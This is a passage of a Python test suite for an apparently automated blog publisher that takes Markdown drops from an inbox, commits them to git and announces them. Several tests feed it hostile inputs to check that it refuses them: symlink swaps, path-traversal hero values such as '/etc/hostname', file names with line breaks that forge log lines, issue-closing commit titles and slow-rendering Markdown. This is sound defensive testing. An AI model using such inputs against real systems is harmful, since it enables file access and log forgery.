        assert s.on_master("content/posts/a-new-essay.md") is not None, "the essay did not go out"
        same(len(s.said), 1, "chat lines after the failed move")
        assert s.said[0].startswith('[site-publisher] PUBLISHED "A New Essay"'), s.said
        same(s.inbox_files(), ["a-new-essay.md"], "the source stays")
        assert s.log_has("ERROR a-new-essay.md"), s.logged
    finally:
        s.folders.published.chmod(0o700)
    same(s.run(), 0, "exit code once published/ can be written")
    same(len(s.said), 1, "chat lines after the move: it is not said twice")
    assert (s.folders.published / "a-new-essay.md").is_file() and s.inbox_files() == []
    same(rel.read_state(s.settings.state_file).get("pending"), {}, "the pending entry")


def the_publishers_folders_must_be_real_folders(make) -> None:
    """If the inbox or one of its two side folders is a symbolic link, the door does nothing through it:
    no file is read, moved or written, and Konrad is told once."""
    s = make()
    elsewhere = s.folder / "elsewhere"
    elsewhere.mkdir()
    (elsewhere / "kept.md").write_text("a file of someone else's\n")
    s.folders.rejected.symlink_to(elsewhere)
    s.drop("would-be-rejected.md", "See [[A Vault Note]].\n")
    same(s.run(), 1, "exit code")
    same(sorted(p.name for p in elsewhere.iterdir()), ["kept.md"], "the folder the link points at")
    same(s.inbox_files(), ["would-be-rejected.md"], "the inbox")
    assert len(s.said) == 1 and "PARKED the inbox" in s.said[0] and "inbox/rejected is a symbolic link or not a folder" in s.said[0], s.said
    same(s.run(), 1, "exit code of the next run")
    same(len(s.said), 1, "chat lines")
    # the inbox itself replaced by a link to a folder of other Markdown files
    s = make()
    other = s.folder / "notes"
    other.mkdir()
    (other / "a-private-note.md").write_text('---\ntitle: "Private"\ndate: 2026-11-29\nexcerpt: "e"\n---\nNot for the site.\n')
    s.inbox.rmdir()
    s.inbox.symlink_to(other)
    same(s.run(), 1, "exit code")
    same((sorted(p.name for p in other.iterdir()), s.commits()), (["a-private-note.md"], 1), "nothing read, moved or published")
    assert "PARKED the inbox" in s.said[0], s.said


def a_drop_named_after_a_publisher_folder_moves_nothing_else(make) -> None:
    """A drop called published.md or rejected.md is refused, and the folder of that name stays where it is."""
    s = make()
    s.drop("a-new-essay.md")
    s.run()
    s.drop("published.md")
    s.drop("some-name.md", front="slug: rejected\n")
    same(s.run(), 1, "exit code")
    assert "is the name of one of the publisher's own folders" in s.reasons("published.md"), s.reasons("published.md")
    assert "is the name of one of the publisher's own folders" in s.reasons("some-name.md"), s.reasons("some-name.md")
    assert (s.folders.published / "a-new-essay.md").is_file(), "published/ was moved or emptied"
    same(sorted(p.name for p in s.inbox.iterdir()), ["published", "rejected"], "the inbox")
    same(sorted(p.name for p in s.folders.rejected.iterdir()),
         ["published.md", "published.reason.txt", "some-name.md", "some-name.reason.txt"], "rejected/")


def a_refused_drop_does_not_take_the_picture_folder_of_another_drop(make) -> None:
    """The image folder that goes with a drop is named after its slug. A drop whose slug field names another drop's folder
    and is refused used to take that folder into rejected/ with it, and the other drop, which was fine, was then refused
    for a hero that was not there."""
    s = make()
    png = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    s.drop("a-first-essay.md", '<p style="color: red">Red.</p>\n', front="slug: b-second-essay\n")
    (s.inbox / "b-second-essay").mkdir()
    (s.inbox / "b-second-essay" / "hero.png").write_bytes(png)
    s.drop("b-second-essay.md", title="The Second", front="hero: hero.png\n")
    same(s.run(), 1, "exit code")
    assert "inline style attribute" in s.reasons("a-first-essay.md"), s.reasons("a-first-essay.md")
    assert subprocess.run(["git", "-C", str(s.origin), "cat-file", "-e", "master:static/blog/b-second-essay/hero.png"]).returncode == 0, \
        f"the second drop lost its folder: {s.reasons('b-second-essay.md')}"
    assert not (s.folders.rejected / "b-second-essay").exists()
    same(s.reasons("b-second-essay.md"), "", "reasons for the second drop")


def a_folder_of_pictures_that_is_too_deep_or_too_heavy_is_refused_at_once(make) -> None:
    """A folder 700 levels deep ended in a RecursionError on every run, with the drop stuck in the inbox and nobody told. A
    folder of 300 MB was copied thirty-five times before the gate refused its weight. Each is refused when the copy meets
    the limit, with a reason that names it."""
    s = make()
    png = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    deep = s.inbox / "deep-essay" / "/".join(["a"] * 700)
    deep.mkdir(parents=True)
    (deep / "x.png").write_bytes(png)
    s.drop("deep-essay.md")
    (s.inbox / "heavy-essay").mkdir()
    for number in range(3):
        with open(s.inbox / "heavy-essay" / f"big-{number}.png", "wb") as big:
            big.truncate(100_000_000)       # a file with a hole in it: the test costs nothing, and a copy of it would not
    s.drop("heavy-essay.md")
    (s.inbox / "ordinary-essay" / "out" / "build").mkdir(parents=True)
    (s.inbox / "ordinary-essay" / "out" / "build" / "x.png").write_bytes(png)
    s.drop("ordinary-essay.md")
    same(s.run(), 1, "exit code")
    assert not s.log_has("ERROR"), s.logged
    assert "nested more than" in s.reasons("deep-essay.md"), s.reasons("deep-essay.md")
    assert f"more than {rel.PICTURES_COPY_LIMIT:,} bytes of pictures" in s.reasons("heavy-essay.md"), s.reasons("heavy-essay.md")
    assert s.reasons("ordinary-essay.md") == "" and s.on_master("content/posts/ordinary-essay.md") is not None
    for name in ("deep-essay", "heavy-essay"):
        assert (s.folders.rejected / f"{name}.md").is_file() and (s.folders.rejected / name).is_dir(), name


def a_drop_that_is_still_being_written_is_read_on_a_later_run(make) -> None:
    """A file written in the last minute may be half written. It was read as it was and published as the essay; the whole
    file dropped over it was then a revision. It waits, with a line in the log, and is read once it has been quiet."""
    s = make()
    s.folders.settle = 60
    path = s.drop("a-new-essay.md")
    (s.inbox / "second-essay").mkdir()
    (s.inbox / "second-essay" / "hero.png").write_bytes((ROOT / "static/assets/favicon/favicon-32.png").read_bytes())
    second = s.drop("second-essay.md", front="hero: hero.png\n")
    old = time.time() - 600
    os.utime(second, (old, old))                                   # the file is old; its pictures were written a moment ago
    os.utime(s.inbox / "second-essay", (old, old))
    same(s.run(), 0, "exit code")
    same(s.commits(), 1, "commits on master")
    same(sorted(s.inbox_files()), ["a-new-essay.md", "second-essay.md"], "both wait")
    same(len(s.log_has("WAIT")), 2, "WAIT lines")
    assert "written 0 s ago" in s.log_has("WAIT a-new-essay.md")[0], s.logged
    os.utime(path, (old, old))
    os.utime(s.inbox / "second-essay" / "hero.png", (old, old))
    same(s.run(), 0, "exit code once they have been quiet")
    same(s.commits(), 3, "commits on master")
    # a name in capitals is refused with a reason, not left in the inbox unseen
    s.folders.settle = 0
    (s.inbox / "Notes.MD").write_text("not a post\n")
    s.run()
    assert "a drop is named <slug>.md" in s.reasons("Notes.MD"), s.rejected_names()
    same(s.inbox_files(), [], "files left in the inbox")


def odd_file_names_are_moved_aside_and_nothing_else_moves(make) -> None:
    """Only a name of lowercase letters, digits and hyphens, 3 to 81 long, then .md, is read as a drop. Any
    other name is moved to rejected/ under a name the door chooses, with a reason, and no folder of the
    publisher's own is touched: on Python 3.13 a name of dots alone once reduced to the inbox itself."""
    s = make()
    s.drop("a-new-essay.md")
    s.run()
    s.drop("kept-waiting.md", "See [[A Vault Note]].\n")
    s.run()
    held = {name: (s.inbox / name).read_bytes() for name in s.tree() if (s.inbox / name).is_file()}
    odd = ["...md", "..md", ".md", ".hidden.md", "Upper_Case.md", "a b.md", "\u00e9t\u00e9.md", "ab.md", "x" * 90 + ".md",
           "line\nbreak.md", "-dash.md", "dot.in.name.md"]
    for name in odd:
        (s.inbox / name).write_text("not a post\n")
    (s.inbox / "folder-drop.md").mkdir()      # a good name, but a folder: refused for that, and moved whole
    s.drop("still-waiting.md")
    same(s.run(), 1, "exit code")
    after = {name: (s.inbox / name).read_bytes() for name in s.tree() if (s.inbox / name).is_file()}
    for name, was in held.items():
        same(after.get(name), was, f"{name} after the run")
    same(s.inbox_files(), [], "files left in the inbox")
    same(sorted(p.name for p in s.inbox.iterdir()), ["published", "rejected"], "the inbox")
    assert (s.folders.published / "still-waiting.md").is_file(), "the clean drop beside them was not published"
    moved = [name for name in s.rejected_names() if name.endswith(".md") and name not in ("kept-waiting.md", "folder-drop.md")]
    same(len(moved), len(odd), "files moved to rejected/ for their names")
    for name in moved:
        assert b2_publish.SAFE_DROP.fullmatch(name), f"the door chose {name!r}, which is not a safe name"
        reason = s.folders.rejected / (name[:-3] + ".reason.txt")
        assert reason.is_file() and "file name" in reason.read_text(), f"{name}: {reason}"
    assert (s.folders.rejected / "folder-drop.md").is_dir() and "not a regular file" in s.reasons("folder-drop.md")
    same(sorted(b2_publish.door_name(name) for name in odd), sorted(moved), "the names are the door's, from the name alone")
    same(len(s.log_has("REJECT")), len(odd) + 2, "REJECT lines")
    assert all("\n" not in line for line in s.logged + s.said), "a file name started a second line"


def reason_files_never_follow_links(make) -> None:
    """The door writes into rejected/ and published/ through handles on the folders, makes each file new, and
    never opens a name the drop could have made a link: a link there is replaced, and what it pointed at is
    left as it was. A folder in the way gets the file under another name."""
    s = make()
    outside = s.folder / "outside-the-inbox.txt"
    outside.write_text("the host user's own file\n")
    deny_before = s.settings.deny_file.read_text()
    s.folders.rejected.mkdir()
    (s.folders.rejected / "notes.reason.txt").symlink_to(outside)
    (s.folders.rejected / "aaa-first.reason.txt").symlink_to(s.settings.deny_file)
    (s.folders.rejected / "dangling.reason.txt").symlink_to(s.folder / "does-not-exist.txt")
    (s.folders.rejected / "moved.md").symlink_to(outside)
    (s.folders.rejected / "pic-dir").symlink_to(s.folder)
    s.drop("notes.md", front="slug: Bad\n")
    (s.inbox / "aaa-first.md").write_text("no front matter\n")
    (s.inbox / "dangling.md").write_text("no front matter\n")
    (s.inbox / "moved.md").write_text("no front matter\n")
    same(s.run(), 1, "exit code")
    same(outside.read_text(), "the host user's own file\n", "a file a link in rejected/ pointed at")
    same(s.settings.deny_file.read_text(), deny_before, "the deny list")
    assert not (s.folder / "does-not-exist.txt").exists(), "a dangling link was followed and its target made"
    for name in ("notes", "aaa-first", "dangling"):
        path = s.folders.rejected / f"{name}.reason.txt"
        assert path.is_file() and not path.is_symlink() and path.read_text().strip(), f"{name}: reason is not a new regular file"
    assert (s.folders.rejected / "moved.md").is_file() and not (s.folders.rejected / "moved.md").is_symlink()
    # an essay that names a deny term is still refused afterwards, because the list was never touched
    s.drop("the-neighbours.md", "Plantedname lives next door.\n")
    same(s.run(), 1, "exit code")
    assert "deny-term" in s.reasons("the-neighbours.md") and s.on_master("content/posts/the-neighbours.md") is None
    # a folder where the reason file goes: the reason is kept under another name, the drop is still moved, Konrad is told
    t = make()
    (t.folders.rejected / "notes.reason.txt").mkdir(parents=True)
    (t.folders.rejected / "notes.reason.txt" / "kept.txt").write_text("someone's\n")
    t.drop("notes.md", front="slug: Bad\n")
    same(t.run(), 1, "exit code")
    assert not t.log_has("ERROR"), t.logged
    same(len(t.said), 1, "chat lines")
    assert (t.folders.rejected / "notes.md").is_file() and (t.folders.rejected / "notes.reason.txt" / "kept.txt").is_file()
    named = [name for name in t.rejected_names() if name.endswith(".reason.txt") and name != "notes.reason.txt"]
    same(len(named), 1, "reason files under another name")
    assert named[0] in t.said[0] and "must be lowercase-kebab" in (t.folders.rejected / named[0]).read_text(), (named, t.said)
    # a link in the archive slot of an essay with pictures: the link is replaced, what it points at keeps its files
    u = make()
    png = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    elsewhere = u.folder / "elsewhere"
    elsewhere.mkdir()
    (elsewhere / "theirs.txt").write_text("not the door's\n")
    u.folders.published.mkdir()
    (u.folders.published / "with-a-picture").symlink_to(elsewhere)
    (u.folders.published / "with-a-picture.md").symlink_to(elsewhere / "theirs.txt")
    (u.inbox / "with-a-picture").mkdir()
    (u.inbox / "with-a-picture" / "hero.png").write_bytes(png)
    u.drop("with-a-picture.md", front="hero: hero.png\n")
    same(u.run(), 0, "exit code")
    same(sorted(p.name for p in elsewhere.iterdir()), ["theirs.txt"], "the folder a link in published/ pointed at")
    same((elsewhere / "theirs.txt").read_text(), "not the door's\n", "the file a link in published/ pointed at")
    assert (u.folders.published / "with-a-picture" / "hero.png").is_file() and not (u.folders.published / "with-a-picture").is_symlink()


def the_door_keeps_the_folders_it_opened(make) -> None:
    """The side folders are opened once, without following a link, and used through that handle. A folder
    swapped for a link while the run is going is not written through; the run that meets one does nothing."""
    s = make()
    elsewhere = s.folder / "elsewhere"
    elsewhere.mkdir()
    s.drop("first-bad.md", "See [[A Vault Note]].\n")
    s.drop("second-bad.md", "See [[A Vault Note]].\n")
    calls: list[str] = []
    inner = s.settings.gitleaks

    def swap(path: Path, label: str) -> list[str]:
        calls.append(label)
        if calls.count("source") == 2 and label == "source":   # the first reject is done; rejected/ was opened for it
            s.folders.rejected.rename(s.folder / "rejected-moved")
            s.folders.rejected.symlink_to(elsewhere)
        return inner(path, label)

    s.settings.gitleaks = swap
    s.run()
    same(sorted(p.name for p in elsewhere.iterdir()), [], "the folder the swapped link points at")
    same(sorted(p.name for p in (s.folder / "rejected-moved").iterdir() if p.name.endswith(".md")), ["first-bad.md", "second-bad.md"],
         "both rejected drops went into the folder that was opened")
    # a folder that is a link before the first use is not written through either
    t = make()
    elsewhere = t.folder / "elsewhere"
    elsewhere.mkdir()
    t.drop("first-bad.md", "See [[A Vault Note]].\n")
    inner = t.settings.gitleaks

    def swap_first(path: Path, label: str) -> list[str]:
        if label == "source" and not t.folders.rejected.is_symlink():
            t.folders.rejected.symlink_to(elsewhere)      # after the run's own check of the folders, before its first use
        return inner(path, label)

    t.settings.gitleaks = swap_first
    same(t.run(), 1, "exit code")
    same(sorted(p.name for p in elsewhere.iterdir()), [], "the folder the link points at")
    same(t.inbox_files(), ["first-bad.md"], "the drop stays where it is")
    assert len(t.said) == 1 and "PARKED" in t.said[0] and "symbolic link or not a folder" in t.said[0], t.said


def a_move_across_file_systems_parks_the_run(make) -> None:
    """Files go to published/ and rejected/ by renaming, which cannot cross file systems: the door says so
    once and leaves the drop, where it once copied."""
    s = make()
    drop = s.drop("a-new-essay.md", front="slug: Bad\n")
    real = b2_publish.os.rename

    def across(*args, **how):
        raise OSError(18, "Invalid cross-device link")

    b2_publish.os.rename = across
    try:
        same(s.run(), 1, "exit code")
    finally:
        b2_publish.os.rename = real
    assert drop.is_file() and len(s.said) == 1 and "PARKED" in s.said[0] and "another file system" in s.said[0], s.said


def text_a_record_cannot_keep_is_refused_not_left_to_stick(make) -> None:
    """A title, an excerpt, a tag or a hero that holds a character a record cannot keep (a control character, half of a
    surrogate pair, a non-character) once gave an error on every run: the file stayed in the inbox and no one was told. It
    is refused now, with the name of the field. A hero is a file name, never a path (`../../favicon.svg` was published
    as a picture address). A byte order mark at the start of a drop is not part of the text. A drop over the limit
    is refused without being read."""
    s = make()
    refused = {
        "title-control": ("title", dict(title="A\\x7fTitle")), "excerpt-control": ("excerpt", dict(excerpt="An\\x9bexcerpt")),
        "title-half": ("title", dict(title="A\\uD800Title")), "title-nonchar": ("title", dict(title="A\\uFFFETitle")),
        "tag-control": ("tags", dict(front='tags: ["a\\x7fb"]\n')),
        "hero-up": ("hero", dict(front='hero: "../../favicon.svg"\n')), "hero-absolute": ("hero", dict(front='hero: "/etc/hostname"\n')),
        "hero-deeper": ("hero", dict(front='hero: "sub/hero.png"\n')),
    }
    for key, (field, how) in refused.items():
        s.drop(f"x-{key}.md", **how)
    (s.inbox / "x-too-long.md").write_bytes(b"x" * (b2_publish.MAX_DROP + 1))
    bom = s.drop("x-bom.md")
    bom.write_bytes(b"\xef\xbb\xbf" + bom.read_bytes())
    same(s.run(), 1, "exit code")
    assert not s.log_has("ERROR"), s.logged
    same(s.inbox_files(), [], "files left in the inbox")
    for key, (field, how) in refused.items():
        assert f"'{field}'" in s.reasons(f"x-{key}.md"), f"x-{key}: {s.reasons(f'x-{key}.md')!r}"
        assert s.on_master(f"content/posts/x-{key}.md") is None
    assert "longer than 100,000 bytes" in s.reasons("x-too-long.md"), s.reasons("x-too-long.md")
    assert s.record("x-bom")["author"] == "bridge-2" and s.reasons("x-bom.md") == "", s.reasons("x-bom.md")
    same(len(s.said), len(refused) + 2, "chat lines")


def a_title_cannot_close_an_issue_through_the_commit_message(make) -> None:
    """The title of an essay is in the subject of the public commit, and GitHub closes an issue of the repository from a
    commit on its default branch that says "Fixes #4". The title is the agent's; the number is not made a reference."""
    s = make()
    s.drop("a-new-essay.md", title="Fixes #4, closes GH-5 and resolves konradish/other#6")
    same(s.run(), 0, "exit code")
    subject = s.last_commit()[0]
    assert "Fixes # 4" in subject and not re.search(r"#\d|GH-\d", subject), subject
    assert s.record("a-new-essay")["title"] == "Fixes #4, closes GH-5 and resolves konradish/other#6", "the title itself is not changed"


def an_essay_that_is_slow_to_render_is_refused_before_it_reaches_master(make) -> None:
    """The library that turns Markdown into a page is slow on long runs of unfinished links, and an essay that is slow
    stays slow in every build after it. The door refuses a drop that takes too long to render, with the reason."""
    s = make()
    was = rel.RENDER_SECONDS
    rel.RENDER_SECONDS = 1
    try:
        s.drop("slow-essay.md", "[x](" * 15_000)
        s.drop("quick-essay.md", "An ordinary essay.\n", title="A Quick One")
        began = time.monotonic()
        same(s.run(), 1, "exit code")
        assert time.monotonic() - began < 60, "the slow essay was built"
    finally:
        rel.RENDER_SECONDS = was
    assert "seconds to turn into a page" in s.reasons("slow-essay.md"), s.reasons("slow-essay.md")
    assert s.on_master("content/posts/slow-essay.md") is None and s.on_master("content/posts/quick-essay.md") is not None


def a_title_or_a_file_name_cannot_forge_a_line(make) -> None:
    """A title is one line wherever it is used, and a file name with a line break in it cannot start a log line."""
    s = make()
    s.drop("two-lines.md", title="First line\\nPUBLISHED forged.md -> https://site.test/blog/forged")
    (s.inbox / "odd\nPUBLISHED forged.md -> x.md").write_text('---\ntitle: "T"\ndate: 2026-11-29\nexcerpt: "e"\n---\nSee [[A Vault Note]].\n')
    s.run()
    same(s.record("two-lines")["title"], "First line PUBLISHED forged.md -> https://site.test/blog/forged", "the title in the record")
    assert all("\n" not in line for line in s.logged + s.said), [line for line in s.logged + s.said if "\n" in line]
    same([line for line in s.logged if line.startswith("PUBLISHED")], ["PUBLISHED two-lines.md -> https://site.test/blog/two-lines"], "PUBLISHED log lines")
    assert "REJECT odd?PUBLISHED forged.md -> x.md: 1 reason(s)" in s.logged, s.logged


def a_leftover_in_dist_cannot_ride(make) -> None:
    """dist/ is git-ignored, so git clean leaves it. A file left there, and the page of a rejected drop,
    are in neither build of the next run and not in what it publishes."""
    s = make()
    s.drop("rejected-first.md", "See [[A Vault Note]].\n")
    s.drop("styled-first.md", '<p style="color: red">Red.</p>\n')
    same(s.run(), 1, "exit code")
    site = s.settings.site_dir
    (site / "dist" / "blog").mkdir(parents=True, exist_ok=True)
    (site / "dist" / "blog" / "left-over.html").write_text("<p>from a rejected drop</p>")
    (site / "dist" / "blog" / "styled-first.html").write_text("<p>from a rejected drop</p>")
    same(sh(["git", "status", "--porcelain"], cwd=site), "", "git sees nothing in the ignored folder")
    s.drop("good-next.md")
    same(s.run(), 0, "exit code")
    same(s.last_commit()[1], ["content/posts/good-next.md"], "files in the commit")
    assert (site / "dist" / "blog" / "left-over.html").is_file(), "the publisher's clean removed an ignored file; the check proves nothing"
    with tempfile.TemporaryDirectory(dir=s.folder) as tmp:
        rel.export(s.origin, "master", Path(tmp) / "tree")
        assert not (Path(tmp) / "tree" / "dist").exists(), "dist/ reached master"
        rel.build_tree(Path(tmp) / "tree", Path(tmp) / "dist")
        built = sorted(p.name for p in (Path(tmp) / "dist" / "blog").glob("*.html"))
        same(built, ["good-next.html", "his-post.html", "old-essay.html", "second-essay.html"], "post pages in a build of master")
        # and the build itself starts from an empty folder
        (Path(tmp) / "dist" / "blog" / "left-over.html").write_text("old")
        rel.build_tree(Path(tmp) / "tree", Path(tmp) / "dist")
        assert not (Path(tmp) / "dist" / "blog" / "left-over.html").exists(), "the build kept a file that was in its output folder"


def pushed_and_not_live_is_said_as_that(make) -> None:
    """If the page does not answer in time, the chat says "pushed, not live yet" with the commit, the exit
    code is not zero, and nothing claims PUBLISHED. The next run that sees it live announces it once."""
    s = make()
    s.goes_live = False
    drop = s.drop("slow-to-appear.md")
    same(s.run(), 1, "exit code")
    commit = s.head()
    same(s.last_commit()[1], ["content/posts/slow-to-appear.md"], "it was pushed")
    same(len(s.said), 1, "chat lines")
    assert s.said[0].startswith(f'[site-publisher] PUSHED "A New Essay": pushed, not live yet. Commit {commit[:7]}.'), s.said[0]
    assert "PUBLISHED" not in s.said[0].replace("not announced as PUBLISHED", ""), s.said[0]
    assert not s.log_has("PUBLISHED") and drop.is_file() and not s.folders.published.exists()
    same(s.run(), 1, "exit code while still not live")
    same((len(s.said), s.head()), (1, commit), "nothing new is said or pushed")
    s.goes_live = True
    same(s.run(), 0, "exit code once live")
    same(s.said[1:], ['[site-publisher] PUBLISHED "A New Essay" -> https://site.test/blog/slow-to-appear (live). '
                      "Source moved to output/publish/published/."], "the announcement")
    same(s.head(), commit, "master")
    assert (s.folders.published / "slow-to-appear.md").is_file() and s.inbox_files() == []
    same(rel.read_state(s.settings.state_file).get("pending"), {}, "what is still waiting")


class Stopped(BaseException):
    """The publisher's process ending where it stands: a kill or a reboot, not an error it can catch."""


def a_run_that_stops_after_the_push_still_announces(make) -> None:
    """The door writes down what it is about to push before it pushes. A run that stops between the push
    and the announcement is finished by the next run: it waits for the page and announces, once."""
    def stop(url: str, needles: list[str]) -> bool:
        raise Stopped()

    def stopped_run(s) -> None:
        s.settings.wait_live = stop
        try:
            s.run()
        except Stopped:
            s.settings.wait_live = s.live
        else:
            raise AssertionError("the run was not stopped; the check proves nothing")

    s = make()
    drop = s.drop("cut-short.md")
    stopped_run(s)
    commit = s.head()
    same(s.last_commit()[1], ["content/posts/cut-short.md"], "it was pushed")
    same((s.said, drop.is_file(), s.folders.published.exists()), ([], True, False), "nothing announced, nothing moved")
    waiting = rel.read_state(s.settings.state_file)["pending"]["cut-short"]
    same((waiting["word"], waiting["commit"], waiting["title"]), ("PUBLISHED", commit, "A New Essay"), "what was written down before the push")
    same(s.run(), 0, "exit code of the next run")
    same(s.said, ['[site-publisher] PUBLISHED "A New Essay" -> https://site.test/blog/cut-short (live). '
                  "Source moved to output/publish/published/."], "the announcement")
    same(s.log_has("PUBLISHED"), ["PUBLISHED cut-short.md -> https://site.test/blog/cut-short"], "the log line")
    same((s.head(), s.inbox_files()), (commit, []), "master, and the inbox")
    assert (s.folders.published / "cut-short.md").is_file(), "the source was not moved to published/"
    same(rel.read_state(s.settings.state_file).get("pending"), {}, "what is still waiting")
    # once: the same file again is an ordinary SKIP
    s.drop("cut-short.md")
    same(s.run(), 0, "exit code")
    same((len(s.said), len(s.log_has("SKIP"))), (1, 1), "chat lines, SKIP lines")
    # a revision cut short the same way is announced UPDATED, once
    s.clock = CLOCK + dt.timedelta(hours=2)
    s.drop("cut-short.md", "A corrected paragraph about checks.\n")
    stopped_run(s)
    same((len(s.said), rel.read_state(s.settings.state_file)["pending"]["cut-short"]["word"]), (1, "UPDATED"), "chat lines, and the word written down")
    same(s.run(), 0, "exit code of the next run")
    same([line.split('"')[0] for line in s.said], ["[site-publisher] PUBLISHED ", "[site-publisher] UPDATED "], "chat")
    same(rel.read_state(s.settings.state_file).get("pending"), {}, "what is still waiting")
    # an essay never announced stays PUBLISHED when its file is revised before the next run
    s = make()
    s.drop("cut-short.md")
    stopped_run(s)
    s.clock = CLOCK + dt.timedelta(hours=2)
    s.drop("cut-short.md", "A corrected paragraph about checks.\n")
    same(s.run(), 0, "exit code")
    same([line.split('"')[0] for line in s.said], ["[site-publisher] PUBLISHED "], "chat")
    # the same when the run stops inside the push, the moment the remote has taken it
    s = make()
    s.drop("cut-short.md")

    def push_then_stop(site_dir: Path, branch: str) -> None:
        rel.git_push(site_dir, branch)
        raise Stopped()

    s.settings.push = push_then_stop
    try:
        s.run()
    except Stopped:
        s.settings.push = s.push
    else:
        raise AssertionError("the run was not stopped; the check proves nothing")
    same((s.commits(), s.said), (2, []), "pushed, and nothing announced")
    same(s.run(), 0, "exit code of the next run")
    same([line.split('"')[0] for line in s.said], ["[site-publisher] PUBLISHED "], "chat")
    same(s.commits(), 2, "commits on master")


def a_push_that_failed_is_not_waited_for(make) -> None:
    """What was written down before a push counts only if that commit reached master. After a push that
    failed, the unchanged essay dropped again is an ordinary SKIP: no wait for a page that will never come."""
    s = make()
    s.drop("a-new-essay.md")
    same(s.run(), 0, "exit code")
    s.pushes = False
    s.clock = CLOCK + dt.timedelta(hours=2)
    revision = s.drop("a-new-essay.md", "A corrected paragraph about checks.\n")
    same(s.run(), 1, "exit code when the push fails")
    assert "a-new-essay" in rel.read_state(s.settings.state_file)["pending"], "nothing was written down before the push; the check proves nothing"
    revision.unlink()        # Bridge-2 takes the revision back and drops the essay as it was
    s.pushes = True
    waits: list[str] = []
    s.settings.wait_live = lambda url, needles: (waits.append(url), False)[1]
    s.drop("a-new-essay.md")
    same(s.run(), 0, "exit code")
    same(waits, [], "waits for a page")
    same(len(s.log_has("SKIP")), 1, "SKIP lines")
    same(rel.read_state(s.settings.state_file).get("pending"), {}, "what is still waiting")
    same([line.split(" ")[1] for line in s.said], ["PUBLISHED", "PARKED"], "chat")


def wait_until_live_reads_the_page(make) -> None:
    """Live means: the address answers 200 after redirects, with the title and this release's time in it."""
    seen: list[str] = []
    clock = iter(range(0, 10_000, 15))
    pages = iter([(404, ""), (200, "<h1>Another title</h1>"), (200, "<h1>It&#39;s here</h1> 2026-11-29T16:00:00Z")])

    def fetch(url: str) -> tuple[int, str]:
        seen.append(url)
        return next(pages)

    live = rel.wait_until_live("https://site.test/blog/x", ["It's here", "2026-11-29T16:00:00Z"], fetch=fetch,
                               sleep=lambda seconds: None, clock=lambda: next(clock))
    same((live, seen), (True, ["https://site.test/blog/x?cb=1", "https://site.test/blog/x?cb=2", "https://site.test/blog/x?cb=3"]), "polling")
    clock = iter(range(0, 10_000, 15))
    tries: list[str] = []
    never = rel.wait_until_live("https://site.test/blog/x", ["It's here"], fetch=lambda url: (tries.append(url), (200, "old page"))[1],
                                sleep=lambda seconds: None, clock=lambda: next(clock))
    same((never, len(tries)), (False, rel.LIVE_WAIT // rel.LIVE_EVERY), "gives up after ten minutes")


def dry_run_leaves_no_trace(make) -> None:
    """--dry-run does everything except commit, push, wait and announce, and leaves nothing behind."""
    s = make()
    good = s.drop("would-publish.md")
    bad = s.drop("would-reject.md", "See [[A Vault Note]].\n")
    s.run(dry_run=True)   # the first dry run makes the publisher's clone, as a first real run would

    def seen() -> tuple:
        site = s.settings.site_dir
        return (s.inbox_files(), good.read_bytes(), bad.read_bytes(), s.folders.published.exists(), s.folders.rejected.exists(),
                s.head(), s.commits(), list(s.said), s.settings.state_file.exists(),
                sh(["git", "rev-parse", "HEAD"], cwd=site), sh(["git", "status", "--porcelain", "--ignored"], cwd=site))

    before = seen()
    s.logged.clear()
    same(s.run(dry_run=True), 1, "exit code (one of the two would be rejected)")
    same(seen(), before, "everything a run can touch")
    same(s.log_has("DRY-RUN OK"), ["DRY-RUN OK would-publish.md -> /blog/would-publish (clean; not committed)"], "log")
    same(s.log_has("REJECT"), ["REJECT would-reject.md: 1 reason(s)"], "log")
    same(s.logged[0], "inbox: 2 file(s) (dry-run)", "first log line")


def one_run_at_a_time(make) -> None:
    """A second run while one holds the lock does nothing and exits 0."""
    import fcntl
    s = make()
    s.drop("a-new-essay.md")
    with s.folders.lock.open("w") as held:
        fcntl.flock(held, fcntl.LOCK_EX | fcntl.LOCK_NB)
        same(s.run(), 0, "exit code")
    same((s.logged, s.inbox_files(), s.commits()), (["another run holds the lock; exiting"], ["a-new-essay.md"], 1), "nothing happened")


def a_failed_push_parks(make) -> None:
    """When the push fails the essay is not at fault: nothing is rejected, the clone is put back, and the next run tries again."""
    s = make()
    s.pushes = False
    drop = s.drop("a-new-essay.md")
    same(s.run(), 1, "exit code")
    assert drop.is_file() and not s.folders.rejected.exists(), "the drop was moved"
    assert len(s.said) == 1 and "PARKED" in s.said[0] and "commit or push failed, nothing is published" in s.said[0], s.said
    assert "the remote did not take the push fatal: and git said so on a second line" in s.said[0], s.said[0]
    assert all("\n" not in line for line in s.said + s.logged), "a message of several lines went out as several lines"
    site = s.settings.site_dir
    same((sh(["git", "rev-parse", "HEAD"], cwd=site).strip(), sh(["git", "status", "--porcelain"], cwd=site)), (s.head(), ""), "the clone")
    s.pushes = True
    same(s.run(), 0, "exit code of the next run")
    assert s.said[-1].startswith("[site-publisher] PUBLISHED"), s.said
    same(rel.read_state(s.settings.state_file).get("pending"), {}, "what is still waiting")


def the_commit_holds_only_the_posts_files(make) -> None:
    """Whatever else is lying in the checkout, the commit adds the record and the image folder and nothing more."""
    s = make()
    b2_publish.ensure_site_checkout(s.settings)
    site = s.settings.site_dir
    (site / "notes.txt").write_text("not part of any post\n")
    source = rel.Source(name="a-new-essay.md", slug="a-new-essay", title="A New Essay", excerpt="e", tags=[],
                        date=dt.date(2026, 11, 29), hero=None, body="Words.\n")
    outcome = rel.release(source, b2_publish.DOOR, s.settings)
    same(outcome.kind, "published", "outcome")
    same(s.last_commit()[1], ["content/posts/a-new-essay.md"], "files in the commit")
    same(sh(["git", "status", "--porcelain"], cwd=site), "?? notes.txt\n", "the checkout afterwards")


def the_publisher_must_be_the_code_on_master(make) -> None:
    """A publisher whose own code is not the code on master does not publish with it."""
    s = make()
    s.change_master({"scripts/release.py": s.on_master("scripts/release.py") + "\n# a later version\n"})
    drop = s.drop("a-new-essay.md")
    same(s.run(), 1, "exit code")
    assert drop.is_file() and "PARKED" in s.said[0] and "this publisher is not the code on master: scripts/release.py differs" in s.said[0], s.said
    same(s.commits(), 2, "commits on master")
    # What counts is the code the process loaded, not the files that are in the clone when the check is made: the
    # door resets its clone to master before it checks, so the files on disk always equal master after that.
    t = make()
    drop = t.drop("a-new-essay.md")
    loaded = dict(rel.RUNNING)
